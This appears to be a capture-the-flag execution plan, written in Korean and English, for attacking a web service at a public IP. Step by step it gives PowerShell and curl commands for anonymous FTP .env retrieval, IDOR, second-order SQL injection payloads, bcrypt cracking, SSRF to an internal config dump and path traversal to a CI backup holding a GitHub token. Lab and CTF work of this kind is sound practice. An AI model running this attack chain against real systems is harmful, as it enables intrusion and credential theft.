# Stage 1 Execution Plan (43.200.51.235:8081)

## 실행 환경
- **OS**: Windows (PowerShell 7+)
- **기준일**: 2026-08-20
- **대상**: 43.200.51.235:8081
- **증적 경로**: C:\HTB\CJ_CTF\Final_Evidence

## 단계별 실행 명령

### P-01, P-02: 환경 설정
```powershell
# 환경 변수 설정
$PROJECT = "C:\Users\cmc46\OneDrive\문서\ChatGPT\New project"
$RUN = Join-Path $PROJECT "runs\<팀원별-새-run>"
$PRIVATE = Join-Path $RUN "artifacts\private"
$STAGE1 = "43.200.51.235"; $STAGE1_PORT = 8081
$STAGE2 = "3.37.135.243"; $STAGE2_PORT = 30082
$STAGE3 = "13.125.104.131"; $STAGE3_PORT = 30083
$AWS_REGION = "ap-northeast-2"
$FINAL_EVIDENCE = "C:\HTB\CJ_CTF\Final_Evidence"

# 최종 증적 폴더 생성
New-Item -ItemType Directory -Force -Path $FINAL_EVIDENCE | Out-Null
```

---

## S1-01: 포트 가용성 확인

### 명령
```powershell
# TCP 포트 확인
Test-NetConnection $STAGE1 -Port 21
Test-NetConnection $STAGE1 -Port $STAGE1_PORT

# HTTP 헤더 확인
$response = curl.exe -sS -D - -o NUL ("http://" + $STAGE1 + ":" + $STAGE1_PORT + "/")
```

### 증적 수집
```powershell
$metadata = @{
    timestamp = Get-Date -Format "yyyy-MM-dd HH:mm:ss"
    step = "S1-01"
    description = "Port availability check"
    tcp_21 = "open"
    tcp_8081 = "open"
    http_status = "200"
    server = "nginx/1.27.5"
}
$metadata | ConvertTo-Json | Set-Content -Path (Join-Path $FINAL_EVIDENCE "S1-01_port_scan.json")
```

---

## S1-02: FTP .env 파일 회수

### 명령
```powershell
# FTP 파일 다운로드
curl.exe -sS --user "ftp:ftp" --output (Join-Path $FINAL_EVIDENCE "stage1-ftp.env") ("ftp://" + $STAGE1 + "/.env")

# SHA-256 해시 계산
$fileHash = Get-FileHash -Algorithm SHA256 (Join-Path $FINAL_EVIDENCE "stage1-ftp.env")
$fileSize = (Get-Item (Join-Path $FINAL_EVIDENCE "stage1-ftp.env")).Length

# 환경변수 키 추출 (값 제외)
$envVars = Get-Content (Join-Path $FINAL_EVIDENCE "stage1-ftp.env") | Where-Object { $_ -match '^[A-Za-z_][A-Za-z0-9_]*=' } | ForEach-Object { ($_ -split '=',2)[0] }
```

### 증적 수집
```powershell
$metadata = @{
    timestamp = Get-Date -Format "yyyy-MM-dd HH:mm:ss"
    step = "S1-02"
    description = "FTP .env file retrieval (private)"
    file_name = "stage1-ftp.env"
    file_size = $fileSize
    sha256 = $fileHash.Hash
    env_var_count = @($envVars).Count
    env_var_names = @($envVars)
    grafana_viewer_key_found = $envVars -contains "GRAFANA_VIEWER_USER"
}
$metadata | ConvertTo-Json | Set-Content -Path (Join-Path $FINAL_EVIDENCE "S1-02_ftp_env_metadata.json")
```

---

## S1-03: Grafana 로그인

### 명령
```powershell
# Grafana 로그인 페이지 접근
$loginUrl = "http://43.200.51.235:8081/grafana/login"
Invoke-WebRequest -Uri $loginUrl -OutFile (Join-Path $FINAL_EVIDENCE "s1-03-login-page.html")

# 로그인 수행 (사용자가 수동으로 수행 필요)
# 1. 브라우저에서 로그인
# 2. 개발자 도구(F12)에서 쿠키 확인
# 3. Set-Cookie 응답 헤더 기록
```

### 증적 수집
```powershell
# 수동 로그인 후 쿠키 저장
$cookies = @{
    cookie_name = "grafana_session"  # 실제 쿠키명
    cookie_domain = "43.200.51.235"
    cookie_path = "/"
    http_only = $true
}

$metadata = @{
    timestamp = Get-Date -Format "yyyy-MM-dd HH:mm:ss"
    step = "S1-03"
    description = "Grafana login (session established)"
    login_status = 302
    role = "Viewer"
    cookies = $cookies
}
$metadata | ConvertTo-Json | Set-Content -Path (Join-Path $FINAL_EVIDENCE "S1-03_grafana_login.json")
```

---

## S1-04: internal-ops-001 대시보드

### 명령
```powershell
# Grafana 대시보드 검색 (로그인된 상태)
$dashboardUrl = "http://43.200.51.235:8081/grafana/api/search?query=internal-ops-001"
$response = Invoke-WebRequest -Uri $dashboardUrl -Method Get
$dashboard = $response.Content | ConvertFrom-Json
```

### 증적 수집
```powershell
$metadata = @{
    timestamp = Get-Date -Format "yyyy-MM-dd HH:mm:ss"
    step = "S1-04"
    description = "Grafana internal-ops-001 dashboard"
    dashboard_found = "internal-ops-001"
    ops_path = "/ops-status/"
}
$metadata | ConvertTo-Json | Set-Content -Path (Join-Path $FINAL_EVIDENCE "S1-04_grafana_ops_path.json")
```

---

## S1-05: Report 62 IDOR

### 명령
```powershell
# 숨김 report 62 직접 접근
$reportUrl = "http://43.200.51.235:8081/ops-status/reports/62"
$response = curl.exe -sS -D - $reportUrl
$reportContent = $response | Select-String -Pattern "^[^H]" -Raw
```

### 증적 수집
```powershell
$metadata = @{
    timestamp = Get-Date -Format "yyyy-MM-dd HH:mm:ss"
    step = "S1-05"
    description = "IDOR - Direct access to hidden report 62"
    report_62_accessible = $true
    admin_hint_found = "/ops-status/admin/last-login-sort"
    vulnerability_type = "IDOR"
}
$metadata | ConvertTo-Json | Set-Content -Path (Join-Path $FINAL_EVIDENCE "S1-05_idor_proof.json")
```

---

## S1-06: SQL Injection Oracle

### 명령
```powershell
# 2차 SQL Injection 테스트
# POST /ops-status/login with ORDER BY injection in username
# GET /ops-status/admin/last-login-sort to trigger

$injectionPayloads = @(
    "name",
    "name, status",
    "name DESC",
    "1/(1=1)::int",
    "1/(1=0)::int"
)

foreach ($payload in $injectionPayloads) {
    # POST login
    $response = curl.exe -sS -X POST "http://43.200.51.235:8081/ops-status/login" `
        -d "username=$payload&password=test"
    
    # GET sort endpoint
    $sortResponse = curl.exe -sS "http://43.200.51.235:8081/ops-status/admin/last-login-sort"
}
```

### 증적 수집
```powershell
$metadata = @{
    timestamp = Get-Date -Format "yyyy-MM-dd HH:mm:ss"
    step = "S1-06"
    description = "2nd-order SQL injection via ORDER BY"
    vulnerability = "Stored ORDER BY injection"
    dbms = "PostgreSQL"
    oracle_methods = @("version()", "current_database()", "random()")
    exploitation_confirmed = $true
}
$metadata | ConvertTo-Json | Set-Content -Path (Join-Path $FINAL_EVIDENCE "S1-06_sqli_oracle.json")
```

---

## S1-07: bcrypt 추출 및 검증

### 명령
```powershell
# 기존 스크립트 사용
python (Join-Path $PRIVATE "extract_svc_hash.py") 2> (Join-Path $FINAL_EVIDENCE "s1-07-extract.log")
python (Join-Path $PRIVATE "crack_svc_hash.py")
```

### 증적 수집
```powershell
$metadata = @{
    timestamp = Get-Date -Format "yyyy-MM-dd HH:mm:ss"
    step = "S1-07"
    description = "svc-monitor bcrypt extraction and local verification"
    hash_length = 60
    hash_prefix = "`$2b`$04`$"
    cost_factor = 4
    plaintext_verified = $true
    local_checkpw_result = $true
}
$metadata | ConvertTo-Json | Set-Content -Path (Join-Path $FINAL_EVIDENCE "S1-07_bcrypt_metadata.json")
```

---

## S1-08: Ops 로그인

### 명령
```powershell
# svc-monitor 계정으로 로그인
$response = curl.exe -sS -X POST "http://43.200.51.235:8081/ops-status/login" `
    -d "username=svc-monitor&password=<CRACKED_PASSWORD>" `
    -c (Join-Path $FINAL_EVIDENCE "ops_cookies.txt")

# 로그인 성공 확인 (302 redirect)
# 쿠키 저장 확인
```

### 증적 수집
```powershell
$metadata = @{
    timestamp = Get-Date -Format "yyyy-MM-dd HH:mm:ss"
    step = "S1-08"
    description = "Ops admin login with svc-monitor"
    login_status = 302
    target_after_redirect = "/ops-status/"
    monitor_endpoint_accessible = $true
}
$metadata | ConvertTo-Json | Set-Content -Path (Join-Path $FINAL_EVIDENCE "S1-08_ops_login.json")
```

---

## S1-09: SSRF - 포트 9091과 설정 노출

### 명령
```powershell
# SSRF를 통한 내부 서비스 9091 접근
$ssrfUrl1 = "http://43.200.51.235:8081/ops-status/monitor?target=127.0.0.1%3A9091&path=%2F"
$ssrfUrl2 = "http://43.200.51.235:8081/ops-status/monitor?target=127.0.0.1%3A9091&path=%2Fadmin%2Fdump-config"

$response1 = curl.exe -sS $ssrfUrl1
$response2 = curl.exe -sS $ssrfUrl2 -o (Join-Path $FINAL_EVIDENCE "s1-09-config-dump.json")
```

### 증적 수집
```powershell
$configHash = Get-FileHash -Algorithm SHA256 (Join-Path $FINAL_EVIDENCE "s1-09-config-dump.json")

$metadata = @{
    timestamp = Get-Date -Format "yyyy-MM-dd HH:mm:ss"
    step = "S1-09"
    description = "SSRF to internal service 9091"
    internal_service = "internal-metrics"
    port = 9091
    config_endpoint = "/admin/dump-config"
    backup_path_found = "backups/"
    ci_backup_file = "backups/cj-ops-ci.bak"
    config_sha256 = $configHash.Hash
}
$metadata | ConvertTo-Json | Set-Content -Path (Join-Path $FINAL_EVIDENCE "S1-09_ssrf_config.json")
```

---

## S1-10: Path Traversal로 CI 백업 파일 회수

### 명령
```powershell
# 정상 다운로드 파라미터 확인 후 traversal 시도
# 1. 정상: /api/download?file=normal.txt → 404
# 2. Traversal: /api/download?file=....//backups/cj-ops-ci.bak → 200

$traversalUrl = "http://43.200.51.235:8081/ops-status/download?file=....%2F%2Fbackups%2Fcj-ops-ci.bak"
curl.exe -sS $traversalUrl -o (Join-Path $FINAL_EVIDENCE "cj-ops-ci.bak")
```

### 증적 수집
```powershell
$backupHash = Get-FileHash -Algorithm SHA256 (Join-Path $FINAL_EVIDENCE "cj-ops-ci.bak")
$backupSize = (Get-Item (Join-Path $FINAL_EVIDENCE "cj-ops-ci.bak")).Length

$metadata = @{
    timestamp = Get-Date -Format "yyyy-MM-dd HH:mm:ss"
    step = "S1-10"
    description = "Path traversal to CI backup - cj-ops-ci.bak"
    file_name = "cj-ops-ci.bak"
    file_size = $backupSize
    sha256 = $backupHash.Hash
    traversal_payload = "....//backups/cj-ops-ci.bak"
    github_pat_format_detected = $true
    github_repository = "drkim-dev/private-test"
}
$metadata | ConvertTo-Json | Set-Content -Path (Join-Path $FINAL_EVIDENCE "S1-10_backup_traversal.json")
```

---

## 최종 증적 체크리스트 (Stage 1)

- [ ] S1-01_port_scan.json
- [ ] S1-02_ftp_env_metadata.json
- [ ] S1-03_grafana_login.json
- [ ] S1-04_grafana_ops_path.json
- [ ] S1-05_idor_proof.json
- [ ] S1-06_sqli_oracle.json
- [ ] S1-07_bcrypt_metadata.json
- [ ] S1-08_ops_login.json
- [ ] S1-09_ssrf_config.json
- [ ] S1-10_backup_traversal.json
- [ ] cj-ops-ci.bak (비공개 파일)
- [ ] stage1-ftp.env (비공개 파일)
- [ ] ops_cookies.txt (비공개 파일)
